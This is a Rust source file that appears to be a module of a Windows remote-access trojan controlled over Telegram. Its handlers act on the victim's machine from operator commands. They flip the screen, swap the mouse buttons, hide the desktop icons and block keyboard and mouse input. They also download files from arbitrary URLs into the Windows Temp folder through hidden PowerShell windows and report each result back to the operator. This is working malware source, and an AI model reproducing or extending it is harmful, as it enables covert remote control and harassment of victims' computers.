use std::process::Command;
use reqwest::blocking::Client;
use crate::telegram::send_message;
use windows::Win32::UI::WindowsAndMessaging::*;
use windows::Win32::System::LibraryLoader::{GetModuleHandleA, GetProcAddress};
use windows::core::PCSTR;

pub fn screen_flip(client: &Client) {
    let ps = r#"
 $sig = '[DllImport("user32.dll")] public static extern int ChangeDisplaySettings(ref byte[] d, int f);'
 $t = Add-Type -Member $sig -Name D -PassThru -Language CSharp
 $m = New-Object byte[] 220
[BitConverter]::WriteInt16($m,68,220)
[BitConverter]::WriteInt32($m,72,0x80)
[BitConverter]::WriteInt32($m,76,2)
 $t::ChangeDisplaySettings([ref]$m,0)
"#;
    let _ = Command::new("powershell").args(["-WindowStyle","Hidden","-NoProfile","-Command", ps]).spawn();
    send_message(client, "<b>Screen</b>\n<pre>flipped 180</pre>");
}

pub fn swap_mouse(client: &Client) {
    unsafe {
        let _ = SystemParametersInfoW(
            SYSTEM_PARAMETERS_INFO_ACTION(0x0021), 1, None,
            SYSTEM_PARAMETERS_INFO_UPDATE_FLAGS(0),
        );
    }
    send_message(client, "<b>Mouse</b>\n<pre>swapped</pre>");
}

pub fn hide_desktop(client: &Client) {
    unsafe {
        let progman = FindWindowA(PCSTR(b"Progman\0".as_ptr()), PCSTR::null());
        if progman.0 != 0 {
            let dv = FindWindowExA(progman, None, PCSTR(b"SHELLDLL_DefView\0".as_ptr()), PCSTR::null());
            if dv.0 != 0 {
                let list = FindWindowExA(dv, None, PCSTR(b"SysListView32\0".as_ptr()), PCSTR::null());
                if list.0 != 0 {
                    let _ = ShowWindow(list, SW_HIDE);
                }
            }
        }
    }
    send_message(client, "<b>Desktop</b>\n<pre>icons hidden</pre>");
}

// FIX: wallpaper via PowerShell Registry + RUNDLL32
pub fn set_wallpaper(client: &Client, path: &str) {
    if path.is_empty() {
        return send_message(client, "<b>Error</b>\n<pre>Usage: #wallpaper &lt;path&gt;</pre>");
    }
    let ps = format!(
        "Set-ItemProperty -Path 'HKCU:\\Control Panel\\Desktop' -Name Wallpaper -Value '{}'; RUNDLL32.EXE user32.dll,UpdatePerUserSystemParameters",
        path.replace("'", "''")
    );
    let _ = Command::new("powershell")
        .args(["-NoProfile", "-WindowStyle", "Hidden", "-Command", &ps])
        .spawn();
    send_message(client, &format!("<b>Wallpaper</b>\n<pre>set to {}</pre>", path));
}

// FIX: wallpaper from URL — download via Invoke-WebRequest in PS, then set
pub fn set_wallpaper_url(client: &Client, url: &str) {
    if url.is_empty() {
        return send_message(client, "<b>Error</b>\n<pre>Usage: #wpu &lt;url&gt;</pre>");
    }
    let ps = format!(
        "try {{ Invoke-WebRequest -Uri '{}' -OutFile 'C:\\Windows\\Temp\\wp.jpg' -UseBasicParsing; Set-ItemProperty -Path 'HKCU:\\Control Panel\\Desktop' -Name Wallpaper -Value 'C:\\Windows\\Temp\\wp.jpg'; RUNDLL32.EXE user32.dll,UpdatePerUserSystemParameters; Write-Output 'OK' }} catch {{ Write-Output 'FAIL' }}",
        url.replace("'", "''")
    );
    let result = Command::new("powershell")
        .args(["-NoProfile", "-WindowStyle", "Hidden", "-Command", &ps])
        .output();
    match result {
        Ok(o) if String::from_utf8_lossy(&o.stdout).contains("OK") => {
            send_message(client, "<b>Wallpaper</b>\n<pre>set from URL</pre>");
        }
        _ => send_message(client, "<b>Error</b>\n<pre>download or set failed</pre>"),
    }
}

// FIX: block input
pub fn block_input(client: &Client, args: &str) {
    let secs: u64 = args.parse().unwrap_or(10);
    if secs > 300 {
        return send_message(client, "<b>Error</b>\n<pre>max 300 seconds</pre>");
    }
    unsafe {
        if windows::Win32::UI::Input::KeyboardAndMouse::BlockInput(true).is_err() {
            return send_message(client, "<b>Error</b>\n<pre>needs admin</pre>");
        }
    }
    send_message(client, &format!("<b>Input blocked</b>\n<pre>{}s</pre>", secs));
    std::thread::spawn(move || {
        std::thread::sleep(std::time::Duration::from_secs(secs));
        unsafe { let _ = windows::Win32::UI::Input::KeyboardAndMouse::BlockInput(false); }
    });
}

// FIX: beep via dynamic Beep API from kernel32 — no console needed
pub fn beep(client: &Client, args: &str) {
    let parts: Vec<&str> = args.split_whitespace().collect();
    let freq: u32 = parts.get(0).and_then(|s| s.parse().ok()).unwrap_or(800);
    let dur: u32 = parts.get(1).and_then(|s| s.parse().ok()).unwrap_or(500);
    unsafe {
        let k32 = b"kernel32.dll\0";
        if let Ok(h) = GetModuleHandleA(PCSTR(k32.as_ptr() as *const u8)) {
            let name = b"Beep\0";
            if let Some(addr) = GetProcAddress(h, PCSTR(name.as_ptr() as *const u8)) {
                let func: unsafe extern "system" fn(u32, u32) -> i32 = std::mem::transmute(addr);
                let _ = func(freq, dur);
            }
        }
    }
    send_message(client, &format!("<b>Beep</b>\n<pre>{}Hz {}ms</pre>", freq, dur));
}

// sound — plays .wav or .mp3 from local path OR URL
pub fn play_sound(client: &Client, args: &str) {
    if args.is_empty() {
        return send_message(client, "<b>Error</b>\n<pre>Usage: #sound &lt;path or URL&gt;</pre>");
    }
    let local_path = if args.starts_with("http") {
        let ext = if args.to_lowercase().ends_with(".mp3") { "mp3" } else { "wav" };
        let path = format!("C:\\Windows\\Temp\\snd.{}", ext);
        send_message(client, "<b>Sound</b>\n<pre>downloading...</pre>");
        let ps_dl = format!(
            "try {{ Invoke-WebRequest -Uri '{}' -OutFile '{}' -UseBasicParsing; Write-Output 'OK' }} catch {{ Write-Output 'FAIL' }}",
            args.replace("'", "''"), path.replace("\\", "\\\\")
        );
        let result = Command::new("powershell")
            .args(["-NoProfile", "-WindowStyle", "Hidden", "-Command", &ps_dl])
            .output();
        match result {
            Ok(o) if String::from_utf8_lossy(&o.stdout).contains("OK") => path,
            _ => { send_message(client, "<b>Error</b>\n<pre>download failed</pre>"); return; }
        }
    } else {
        args.to_string()
    };
    let is_mp3 = local_path.to_lowercase().ends_with(".mp3");
    let ps = if is_mp3 {
        format!("$w = New-Object -ComObject WMPlayer.OCX.7; $w.URL = '{}'; $w.controls.play(); Start-Sleep -Seconds 10", local_path.replace("'", "''"))
    } else {
        format!("$p = New-Object System.Media.SoundPlayer '{}'; $p.PlaySync();", local_path.replace("'", "''"))
    };
    let _ = Command::new("powershell")
        .args(["-NoProfile", "-WindowStyle", "Hidden", "-Command", &ps])
        .spawn();
    send_message(client, &format!("<b>Sound</b>\n<pre>playing {}</pre>", local_path));
}
